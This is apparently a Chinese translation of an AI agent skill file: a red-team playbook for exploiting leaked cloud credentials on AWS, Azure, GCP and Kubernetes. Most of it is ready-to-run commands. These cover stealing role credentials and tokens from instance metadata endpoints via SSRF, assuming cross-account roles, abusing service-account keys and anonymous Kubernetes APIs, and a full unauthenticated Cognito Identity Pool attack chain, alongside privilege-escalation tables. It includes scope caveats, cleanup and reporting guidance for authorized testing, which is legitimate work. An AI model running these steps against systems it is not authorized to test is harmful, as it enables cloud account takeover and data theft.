---
name: cloud-iam-deep
description: Cloud IAM red-team attack chain across AWS, Azure, GCP — focused on EXTERNAL exploitation paths and post-credential-discovery privilege analysis. Covers IAM enumeration (aws iam, az role, gcloud iam), STS/AssumeRole chaining, Azure Managed Identity abuse (via SSRF/leak), GCP service account JSON abuse, IMDSv1/v2 attacks via SSRF, K8s ServiceAccount token privilege analysis once held (token discovery / cluster exposure is owned by hunt-k8s), role-trust-policy confused-deputy, cross-account assume-role enumeration, IAM privilege escalation patterns (24+ AWS, 8+ Azure, 6+ GCP), and AWS Cognito Identity Pool unauthenticated-role attack chain (GetId → GetCredentialsForIdentity → IAM role abuse). Built for the case where recon yields a credential (key, JSON, token) and you need to know what it grants and how to escalate. Use when an AWS key / Azure secret / GCP service account JSON / K8s SA token surfaces from a code repo, JS bundle, APK, breach corpus, or SSRF chain.
sources: aws-iam-docs, azure-rbac-docs, gcp-iam-docs, hackingthe.cloud, pacu, peirates, prowler, rhinosecuritylabs_research, hackerone_public
report_count: 6
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/cloud-iam-deep/SKILL.md](../../../../skills/cloud-iam-deep/SKILL.md)

## 何时使用

触发条件：

- 云凭据浮出（密钥、secret、令牌、JSON 文件）
- SSRF 链触达 IMDS / 元数据端点
- APK / git 泄露暴露内嵌的云密钥
- 侦察发现公开的 S3/GCS/Azure-blob，且你能验证其权限
- Kubernetes API 或服务账号令牌被暴露
- 云托管实例上的 RCE 之后 — 转向云控制平面

不要用于：

- 仅本地部署的环境（使用 AD 攻击技能 — 但按仅限外部的边界，那些属于范围外）
- 恰好部署在 AWS 上的 Web2 漏洞 — 使用相应的 `hunt-*` 技能

---

## 凭据识别（最初 60 秒）

```bash
# AWS access key patterns
AKIA[0-9A-Z]{16}                # IAM user access key (long-term)
ASIA[0-9A-Z]{16}                # STS temporary credential
AGPA[0-9A-Z]{16}                # IAM group
AIDA[0-9A-Z]{16}                # IAM user (user-id)
AROA[0-9A-Z]{16}                # IAM role
ANPA[0-9A-Z]{16}                # Managed policy

# AWS secret pattern (40-char base64-ish — context required)
[A-Za-z0-9/+=]{40}              # AWS secret access key

# Azure
AccountKey=[A-Za-z0-9+/=]{86}   # Storage account key
client_secret pattern + UUID    # Azure AD app credential

# GCP service account JSON
{
  "type": "service_account",
  "project_id": "...",
  "private_key_id": "...",
  "private_key": "-----BEGIN PRIVATE KEY-----..."
}

# K8s SA token (JWT format — decode to confirm)
eyJhbGciOiJSUzI1...     # decode kid claim to see issuer
```

---

## AWS — 只读验证（安全的第一步）

```bash
# Set credential
export AWS_ACCESS_KEY_ID="AKIA..."
export AWS_SECRET_ACCESS_KEY="..."

# 1. WHO am I?
aws sts get-caller-identity
# Returns: UserId, Account, Arn
# Arn tells you: IAM user vs role, account ID, name

# 2. WHAT can I do? (the privesc question)
# Try common read-only first — failures still inform you
aws iam list-users 2>&1 | head -5
aws iam list-roles 2>&1 | head -5
aws iam list-policies 2>&1 | head -5
aws iam list-groups 2>&1 | head -5

# 3. WHAT policies are attached to me?
aws iam list-attached-user-policies --user-name <self>
aws iam list-user-policies --user-name <self>          # inline policies
aws iam list-groups-for-user --user-name <self>

# 4. Service-by-service surface
aws ec2 describe-instances --max-items 1 2>&1 | head
aws s3 ls 2>&1 | head -10
aws lambda list-functions --max-items 5 2>&1 | head
aws rds describe-db-instances --max-items 5 2>&1 | head
aws secretsmanager list-secrets --max-results 5 2>&1 | head
aws ssm describe-parameters --max-results 5 2>&1 | head

# 5. Audit any cross-account / external trust
aws iam list-roles --query 'Roles[?contains(AssumeRolePolicyDocument.Statement[0].Principal.AWS, `arn:aws:iam::`)]' 2>&1 | head -20
```

---

## AWS 提权模式（已记录 24+ 种 — `iam_privesc` 技术）

快速查询 — 如果你拥有以下任一 IAM 动作，就通过所列技术提权：

| 你拥有                                                | 提权方式                             |
| ----------------------------------------------------- | ------------------------------------ |
| `iam:CreateAccessKey`                                 | 为任意用户创建访问密钥 → 冒充        |
| `iam:CreateLoginProfile`                              | 为用户设置控制台密码 → 登录          |
| `iam:UpdateLoginProfile`                              | 重置用户的控制台密码                 |
| `iam:AttachUserPolicy`                                | 给自己附加 AdministratorAccess       |
| `iam:AttachGroupPolicy`                               | 给你所在的组附加 AdministratorAccess |
| `iam:AttachRolePolicy` + sts:AssumeRole               | 附加到你能够代入的角色               |
| `iam:PutUserPolicy`                                   | 给自己写入内联 AdministratorAccess   |
| `iam:PutGroupPolicy`                                  | 给组写入内联策略                     |
| `iam:PutRolePolicy`                                   | 给你能够代入的角色写入内联策略       |
| `iam:AddUserToGroup`                                  | 把自己加入管理员组                   |
| `iam:UpdateAssumeRolePolicy` + sts:AssumeRole         | 修改信任关系以允许自己               |
| `iam:CreatePolicyVersion`                             | 为已附加的策略创建带管理员权限的 v2  |
| `iam:SetDefaultPolicyVersion`                         | 将已附加策略切换到管理员版本         |
| `iam:PassRole` + ec2:RunInstances                     | 以管理员角色启动 EC2 → 使用实例凭据  |
| `iam:PassRole` + lambda:CreateFunction/InvokeFunction | 以管理员角色运行代码                 |
| `iam:PassRole` + cloudformation:CreateStack           | CF 栈以管理员身份创建资源            |
| `iam:PassRole` + glue:CreateDevEndpoint               | Notebook 以管理员角色运行            |
| `iam:PassRole` + datapipeline                         | 流水线以管理员角色运行               |
| `iam:PassRole` + codestar:CreateProject               | 新项目获得管理员角色                 |
| `ec2:RunInstances`（AMI 上已带管理员实例配置文件）    | 启动实例，从 IMDS 外泄凭据           |
| `lambda:UpdateFunctionCode`（函数拥有管理员角色）     | 替换代码 → 外泄凭据                  |
| `lambda:UpdateFunctionConfiguration`                  | 添加用于外泄的层 / 环境变量          |
| `cloudformation:UpdateStack`                          | 修改栈以授予自己管理员权限           |
| `sts:AssumeRole`（信任策略允许你）                    | 直接权限跳跃                         |

其中许多破坏性操作在外部红队项目中属于范围外；记录路径，不要总是执行。

---

## AWS — STS / 跨账户 / 角色链

```bash
# Enumerate roles you can assume across accounts
aws iam list-roles --query 'Roles[].[RoleName,AssumeRolePolicyDocument]' --output json > /tmp/roles.json
# Parse for "Principal.AWS" containing different account IDs

# Assume a role
aws sts assume-role --role-arn "arn:aws:iam::OTHER_ACCT:role/CrossAccountRole" --role-session-name "rt-1"

# Set new creds
export AWS_ACCESS_KEY_ID="ASIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..."

# Verify
aws sts get-caller-identity  # should now show OTHER_ACCT

# Re-enumerate from new identity (chain continues)
```

**混淆代理（confused-deputy）模式：** 查找缺失的 `sts:ExternalId`，或允许 `arn:aws:iam::*:role/*` 的信任策略。如果未要求 `ExternalId`，任何人都能代入该角色。

---

## 通过 SSRF 滥用 AWS IMDSv1 / IMDSv2

```bash
# IMDSv1 (legacy, still common — straight GET):
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Returns role name → fetch creds:
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
# JSON with AccessKeyId, SecretAccessKey, Token, Expiration

# IMDSv2 (requires PUT to get a token first — usually mitigates SSRF):
curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"
TOKEN=...
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/

# SSRF bypass for IMDSv2:
# Most server-side fetchers don't issue PUT requests → IMDSv2 blocks them.
# Exception: SSRF in functions that themselves perform requests with custom headers.
```

---

## Azure — 凭据验证

```bash
# Login with a credential
az login --service-principal -u <appId> -p <password> --tenant <tenantId>
# OR with managed identity (from inside Azure VM)
az login --identity

# Who am I?
az account show

# Subscriptions
az account list --output table

# Role assignments (Azure RBAC)
az role assignment list --assignee <objectId> --all
az role assignment list --all --query '[?principalId==`<objectId>`]' --output table

# Resources I can read
az resource list --output table | head -30
az storage account list --output table
az keyvault list --output table
az vm list --output table
```

---

## Azure — 托管标识滥用

```bash
# From inside Azure VM (post-RCE or SSRF to IMDS-equivalent):
# Endpoint: http://169.254.169.254/metadata/identity/oauth2/token
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# Returns access_token for the Managed Identity. Use:
TOKEN="..."
curl -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"

# Get token for Key Vault
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net"

# Get token for Graph
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com"
# → If Managed Identity has Graph permissions, read all M365 data
```

---

## Azure 提权模式

| 你拥有                                                                     | 提权方式                           |
| -------------------------------------------------------------------------- | ---------------------------------- |
| 租户上的 `Microsoft.Authorization/roleAssignments/write`                   | 自授 Owner                         |
| `Microsoft.Authorization/roleDefinitions/write`                            | 修改角色定义以增加权限             |
| `Microsoft.Compute/virtualMachines/runCommand/action`                      | 在 VM 上运行命令（使用 VM 的 MI）  |
| `Microsoft.KeyVault/vaults/secrets/getSecret/action`                       | 读取所有 KV secret                 |
| `Microsoft.Storage/storageAccounts/listkeys/action`                        | 读取所有存储 blob                  |
| `Microsoft.Web/sites/publishxml/action`                                    | 获取发布配置文件 → 应用 RCE        |
| `Microsoft.Web/sites/host/listkeys/action`                                 | Func 应用密钥 → 通过函数触发器 RCE |
| `Microsoft.AAD.Directory.* (App reg) + RoleManagement.ReadWrite.Directory` | 授予自己 Global Admin              |

---

## GCP — 服务账号 JSON

```bash
# Activate
gcloud auth activate-service-account --key-file=sa-leaked.json

# Who am I?
gcloud auth list
gcloud config get-value account
gcloud config get-value project

# What roles does this SA have? (project-level only — not org-level)
gcloud projects get-iam-policy <projectId> \
  --flatten="bindings[].members" \
  --format="table(bindings.role)" \
  --filter="bindings.members:<sa-email>"

# Service-by-service:
gcloud compute instances list 2>&1 | head
gcloud storage buckets list 2>&1 | head
gcloud secrets list 2>&1 | head
gcloud functions list 2>&1 | head
gcloud sql instances list 2>&1 | head
gcloud container clusters list 2>&1 | head
```

---

## GCP 提权模式

| 你拥有                                                      | 提权方式                                |
| ----------------------------------------------------------- | --------------------------------------- |
| 对更高权限 SA 的 `iam.serviceAccounts.getAccessToken`       | 获取该 SA 的令牌                        |
| `iam.serviceAccounts.implicitDelegation`                    | 通过委托 SA 链式调用                    |
| 对更高权限 SA 的 `iam.serviceAccounts.signBlob` / `signJwt` | 为该 SA 伪造 JWT                        |
| `iam.serviceAccountKeys.create`                             | 为任意 SA 创建新密钥 → 冒充             |
| `iam.serviceAccounts.setIamPolicy`                          | 授予自己冒充权限                        |
| `iam.roles.update`（针对自定义角色）                        | 为你拥有的角色添加管理员权限            |
| `cloudfunctions.functions.update`（函数以高权限 SA 运行）   | 替换代码 → 外泄凭据                     |
| `cloudfunctions.functions.call` + 上项                      | 触发替换                                |
| `compute.instances.setMetadata`                             | 添加 ssh-keys 元数据 → 以 root 身份 SSH |
| `compute.instances.setServiceAccount`                       | 为实例附加更高权限的 SA                 |
| `cloudbuild.builds.create`（构建以项目 SA 运行）            | 构建执行攻击者代码                      |
| `deploymentmanager.deployments.create`                      | 以 DM SA 身份创建资源                   |

---

## GCP IMDS 攻击（经 SSRF 或 RCE 后）

```bash
# GCP IMDS endpoint:
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"

# Returns access token. Use:
TOKEN=...
curl -H "Authorization: Bearer $TOKEN" \
  "https://cloudresourcemanager.googleapis.com/v1/projects"
```

---

## Kubernetes — 暴露的 API / SA 令牌

```bash
# Check anonymous access on K8s API
curl -sk "https://k8s.target.com:6443/api/v1/namespaces"

# Anonymous binding (system:anonymous user) — surprisingly common
curl -sk "https://k8s.target.com:6443/api/v1/pods?limit=1"

# If SA token exfil'd (eyJ...):
export TOKEN="eyJ..."
kubectl --token=$TOKEN --server=https://k8s.target.com:6443 --insecure-skip-tls-verify get namespaces
kubectl --token=$TOKEN --server=https://k8s.target.com:6443 --insecure-skip-tls-verify auth can-i --list
kubectl --token=$TOKEN --server=https://k8s.target.com:6443 --insecure-skip-tls-verify get pods -A
kubectl --token=$TOKEN --server=https://k8s.target.com:6443 --insecure-skip-tls-verify get secrets -A
```

### K8s 提权模式

| 你拥有                                      | 提权方式                                       |
| ------------------------------------------- | ---------------------------------------------- |
| 高权限 Pod 上的 `pods/exec`                 | exec 进入拥有管理员 SA 令牌的 Pod              |
| `pods/create` + `serviceaccounts/use`       | 创建挂载管理员 SA 令牌的 Pod                   |
| `secrets/get`                               | 读取集群内任意服务账号令牌                     |
| `clusterrolebindings/create`                | 授予自己 cluster-admin                         |
| `roles/escalate` 或 `clusterroles/escalate` | 为角色添加权限                                 |
| `nodes/proxy`                               | 代理到任意节点上的 kubelet → 通过 kubelet 执行 |
| 角色上的 `bind` 动词                        | 将你未拥有的角色绑定到主体                     |
| 对用户/组/SA 的 `impersonate`               | 以另一主体身份操作                             |

---

## 工具参考

| 工具                 | 云                | 用途                         |
| -------------------- | ----------------- | ---------------------------- |
| **Pacu**             | AWS               | 完整红队框架，100+ 模块      |
| **enumerate-iam.py** | AWS               | 暴力枚举 API 调用以发现权限  |
| **PMapper**          | AWS               | 以图形式可视化提权路径       |
| **CloudFox**         | AWS               | 专注侦察（枚举资源，不提权） |
| **Prowler**          | AWS/Azure/GCP     | 合规扫描 + 枚举              |
| **ScoutSuite**       | AWS/Azure/GCP/OCI | 多云审计                     |
| **AzureHound**       | Azure             | BloodHound 风格的 Azure 图   |
| **MicroBurst**       | Azure             | Azure 专用的侦察与滥用模块   |
| **ROADtools**        | Azure             | Entra ID 枚举工具包          |
| **GCPBucketBrute**   | GCP               | GCS 存储桶权限枚举           |
| **gcpwn**            | GCP               | GCP 专用利用框架             |
| **Peirates**         | K8s               | 容器/集群利用工具包          |
| **kube-hunter**      | K8s               | 从内部/外部自动扫描集群      |
| **kubectl-trace**    | K8s               | 跟踪进程（立足之后）         |

---

## 反模式

- **未经明确许可，不要执行写入/删除操作** — IAM 变更具有破坏性且在审计中可见
- **不要枚举账户范围内的所有内容** — 对拥有 50,000 个用户的账户执行 `aws iam list-users` 又吵又慢
- **未经确认所在正确账户前，不要用非测试凭据使用 `aws *`** — 意外打到生产 = 职业生涯风险
- **不要把“我拥有该凭据”与“该凭据当前有效”混为一谈** — 始终先通过 STS 检查过期 / 轮换
- **不要假设来自某个账户的 STS 令牌可跨账户使用** — 存在区域限制和信任策略
- **不要跳过 CloudTrail/Activity Log 意识** — 每次 API 调用都会被记录；配合 `mid-engagement-ir-detection` 使用
- **不要深入超出 SOW 允许的支点** — 发现管理员凭据并不意味着使用它们；有些评估项目是只读的

---

## 相关技能的衔接

- `hunt-cloud-misconfig` — 首先找到凭据（公开存储桶、经 SSRF 的 IMDS、泄露的 JSON）
- `hunt-ssrf` — SSRF→IMDS 是进入云控制平面的经典链条
- `apk-redteam-pipeline` — APK 密钥提取通常会产生云凭据
- `supply-chain-attack-recon` — CI/CD 流水线存储云凭据；找到它们是单独的工作流
- `m365-entra-attack` — Azure 跨产品；托管标识令牌可转入 Graph
- `mid-engagement-ir-detection` — 云控制平面活动受到监控；预期会有缓解措施

---

## 严重性评分指南

| 发现项                                          | 严重性                               |
| ----------------------------------------------- | ------------------------------------ |
| 策略中带有 `*:*` 的 AWS 访问密钥 → 已确认管理员 | 严重（Critical）                     |
| 在生产项目上拥有 `roles/owner` 的 GCP SA JSON   | 严重（Critical）                     |
| 在互联网暴露的 VM 上拥有 Owner 角色的 Azure MI  | 严重（Critical）                     |
| 对生产数据存储仅有只读权限的泄露凭据            | 高（High）（或视数据敏感性定为严重） |
| 有提权路径但尚未获得管理员的泄露凭据            | 高（High）                           |
| 仅对非敏感数据有读取权限的泄露凭据              | 中（Medium）                         |
| 匿名公开存储桶 — 仅可列表                       | 低/中（Low/Medium）                  |
| 匿名存储桶 — 有写入权限                         | 高（High）                           |

---

## 清理纪律（交付物规范）

如果在评估项目中你：

- 使用 `sts:AssumeRole` 进行了链式调用 — 在 IoC 中记录角色名称与时间
- 创建了任何 IAM 资源（测试用户、角色、策略） — 列出它们并明确确认清理
- 读取了敏感数据（Secrets Manager、KMS 密钥、Storage blob 内容） — 在交付物中注明数据已被查看但未外泄到评估系统之外

云活动极易审计；客户在评估后**会**发现。现在就记录 > 日后措手不及。

---

## AWS Cognito Identity Pool — 未认证角色攻击链（2024-2026 攻击面）

AWS Cognito 有两个经常被混淆的不同服务：**User Pools**（认证提供方）和 **Identity Pools**（联邦身份 → IAM 凭据）。Identity Pools 可以配置 _"Enable access to unauthenticated identities"_ — 这会通过 `cognito-identity:GetId` → `cognito-identity:GetCredentialsForIdentity` 为任何匿名调用者授予一个 IAM 角色。移动应用和 SPA 会在页面包中携带 IdentityPoolId。开发者通常会赋予未认证角色过于宽泛的 IAM 权限，尤其是当该 pool 是为 AWS Amplify / Pinpoint / CloudWatch RUM 配置、且角色策略从未收窄时。

### 步骤 1 — 发现 IdentityPoolId

IdentityPoolId 按 AWS 设计是**公开标识符**（`<region>:<UUID>` 格式）。查找方法：

```bash
# JS bundle / SPA regex (against *.js, *.html, source-map files)
grep -ErohE "identityPoolId[\"'`\s:=]+[\"']([a-z]{2}-[a-z]+-[0-9]:[0-9a-f-]{36})[\"']" .
grep -ErohE "IdentityPoolId[\"'`\s:=]+[\"']([a-z]{2}-[a-z]+-[0-9]:[0-9a-f-]{36})[\"']" .
grep -ErohE "\"PoolId\"\s*:\s*\"([a-z]{2}-[a-z]+-[0-9]:[0-9a-f-]{36})\"" .

# Mobile APK (after jadx decompile)
grep -rEi "identity[_-]?pool[_-]?id" decoded/
grep -rE "\"[a-z]{2}-[a-z]+-[0-9]:[0-9a-f-]{36}\"" decoded/

# Also check
amplifyconfiguration.json
awsconfiguration.json
aws-exports.js
.env.js
*.js.map
```

Wayback CDX 快照、针对顶级域名 + `IdentityPoolId` 的 GitHub 代码搜索，以及从 `index.html` 链接的 JS chunk 是高产的搜索语料库。

### 步骤 2 — `GetId`（未认证）

```bash
aws cognito-identity get-id \
  --identity-pool-id us-east-1:abcd1234-5678-90ab-cdef-1234567890ab \
  --region us-east-1 \
  --no-sign-request
```

`--no-sign-request` 至关重要 — 它告诉 CLI 不要查找环境中的 AWS 凭据。返回 `{"IdentityId": "us-east-1:<uuid>"}`。如果返回 `NotAuthorizedException`，则未认证身份已禁用 — 停止，不可利用。

### 步骤 3 — `GetCredentialsForIdentity`

```bash
aws cognito-identity get-credentials-for-identity \
  --identity-id us-east-1:<returned-uuid> \
  --region us-east-1 \
  --no-sign-request
```

返回真实的 STS 凭据，有效期约 1 小时：`AccessKeyId`（ASIA…）、`SecretKey`、`SessionToken`、`Expiration`。

### 步骤 4 — 确认角色 ARN

```bash
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...
aws sts get-caller-identity
```

返回类似 `arn:aws:sts::<account>:assumed-role/Cognito_<PoolName>Unauth_Role/CognitoIdentityCredentials` 的角色 ARN。账户 ID 此时已泄露。

### 步骤 5 — 枚举角色权限

直接方式（少见）：

```bash
aws iam get-role --role-name Cognito_<PoolName>Unauth_Role
aws iam list-role-policies --role-name Cognito_<PoolName>Unauth_Role
aws iam list-attached-role-policies --role-name Cognito_<PoolName>Unauth_Role
```

黑盒方式（常见情况）— 跨高价值服务发出权限探测，观察 `AccessDenied` 与成功。Pacu 的 `iam__enum_permissions --role-name <name>` 暴力枚举约 500 个 IAM 动作；Andrés Riancho 的 `enumerate-iam.py` 覆盖约 1000 个。常见过度权限：`s3:Get*`/`s3:List*`、`dynamodb:Scan`、`lambda:InvokeFunction`、`appsync:GraphQL`、`cognito-idp:AdminCreateUser`、`iam:PassRole`、`kms:Decrypt`。

### 严重性评分标准

| 发现项                                                                                    | 严重性                          | 理由                    |
| ----------------------------------------------------------------------------------------- | ------------------------------- | ----------------------- |
| 未认证角色拥有 `*:*` 或 `AdministratorAccess`                                             | **严重（Critical）**（9.8+）    | 完整的 AWS 账户接管     |
| 未认证角色对生产客户存储桶拥有 `s3:Get*` / `s3:List*`，或对用户表拥有 `dynamodb:Scan`     | **严重（Critical）**（9.1-9.8） | 大规模 PII / 数据泄露   |
| 未认证角色对生产 API 拥有 `appsync:GraphQL`，或对内部 lambda 拥有 `lambda:InvokeFunction` | **严重（Critical）**（9.0）     | 已认证的后端访问        |
| 未认证角色对关联的 User Pool 拥有 `cognito-idp:Admin*`                                    | **严重（Critical）**（9.1）     | 大规模账户接管原语      |
| 未认证角色拥有 `iam:PassRole` + create-function                                           | **严重（Critical）**（9.8）     | 已记录的提权至管理员    |
| 未认证角色对 Web 托管桶拥有 `s3:PutObject`                                                | **高（High）**（8.1）           | 存储型 XSS / 供应链攻击 |
| 未认证角色对客户 CMK 拥有 `kms:Decrypt`                                                   | **高（High）**（7.5-8.5）       | 取决于密文可达性        |
| 未认证角色对单个硬编码的非敏感资源仅有只读权限                                            | **中（Medium）**（5.3）         | 业务影响有限            |
| 未认证身份已启用但角色策略拒绝一切                                                        | **信息（Informational）**       | 仅为最佳实践偏差        |

### 已披露案例 / 权威文章

1. **Andres Riancho — "Misconfigured Cognito Identity Pools"（2020，2023 年更新）** — 确立该攻击类别的原始研究。针对默认 `*` 策略的未认证池调用 `GetCredentialsForIdentity`。[andresriancho.com](https://andresriancho.com/identity-pools-and-the-default-iam-role-trap/)
2. **Rhino Security Labs — Pacu `cognito__enum_identity_pools` 模块** — 自动化该链步骤 1-5 的生产级工具。[github.com/RhinoSecurityLabs/pacu](https://github.com/RhinoSecurityLabs/pacu/tree/master/pacu/modules/cognito__enum_identity_pools)
3. **NotSoSecure / Claranet — "Exploiting weak configurations in Amazon Cognito"（2023 年 11 月）** — 演示 identityPoolId 提取 → 代入 guest 角色 → S3/DynamoDB/Lambda 枚举的完整过程。指出 RUM、Amplify、Pinpoint 是常在 HTML 中暴露 pool ID 的三个 SDK。[notsosecure.com](https://www.notsosecure.com/exploiting-weak-configurations-in-amazon-cognito/)
4. **HackTricks Cloud — `aws-cognito-unauthenticated-enum`** — 涵盖步骤 1-5 的经典手册。[cloud.hacktricks.wiki](https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-unauthenticated-enum-access/aws-cognito-unauthenticated-enum.html)
5. **Spaceraccoon / Eugene Lim — "Mass Account Takeover via Cognito IdentityPool"（Medium，2020）** — SaaS 提供商在 Amplify 配置中暴露了 IdentityPoolId；未认证角色对关联的 User Pool 拥有 `cognito-idp:AdminConfirmSignUp` + `AdminUpdateUserAttributes` — 静默确认任意注册 + 修改邮箱 = 大规模账户接管。
6. **Datadog Security Labs — "Following AWS Logs Backwards: Cognito Identity Pool Abuse"（2024）** — 跨 Datadog 客户群的遥测显示真实世界中的 Cognito pool 滥用。相当比例的 pool 搭配的策略宽于最低要求。[securitylabs.datadoghq.com](https://securitylabs.datadoghq.com/articles/abusing-aws-cognito-misconfigurations/)

### 报告技巧

报告中始终包含：

- `sts get-caller-identity` 输出（证明角色 ARN + 账户 ID）
- Pacu `iam__enum_permissions` JSON 输出（证明被授予的动作）
- 具体的数据拉取 PoC（一条样例 S3 对象列表、一条已脱敏 PII 的 DynamoDB 记录）

缺少这三项，研判人员会降级为中危。60 秒测试是 `GetId → GetCredentialsForIdentity → sts get-caller-identity`。如果你匿名到达第 3 步，你就有了一个发现项。

交叉引用：`hunt-cloud-misconfig` → `CloudWatch RUM weaponization` 涵盖该攻击类别中 RUM 内嵌的具体变体。

---

## 相关技能与利用链

- **`hunt-ssrf`** — 大多数通往云凭据的外部路径都始于 SSRF 触达元数据服务。链式原语：SSRF + IMDSv1 → 实例角色令牌 → `cloud-iam-deep` 特权提升模式触达生产 S3 / Secrets Manager。
- **`hunt-cloud-misconfig`** — 公开存储桶和暴露的配置是最常见的凭据泄露载体。链式原语：云配置错误（公开 S3 中的 `.env`）+ 泄露的 AWS 访问密钥 → IAM 枚举 → `iam:PassRole` 链至管理员。
- **`supply-chain-attack-recon`** — CI/CD 常持有长期部署凭据。链式原语：暴露的 GitHub Actions OIDC 配置错误 + assume-role 权限 → `cloud-iam-deep` 跨账户角色代入。
- **`m365-entra-attack`** — Azure 托管标识与 Entra 服务主体重叠。链式原语：Azure App Service 上的 SSRF → 托管标识令牌 → `m365-entra-attack` Graph API 枚举 → 跨租户提权。
- **`security-arsenal`** — 加载云 IAM 特权提升 payload 包（24+ AWS、8+ Azure、6+ GCP 提权模式，附 `aws cli` 单行命令）。
- **`triage-validation`** — 应用 Server-State-vs-Policy 闸门：仅有宽松的 IAM 策略并不构成发现项；报告前需演示实际的特权动作（例如读取生产 secret、创建跨账户角色）。
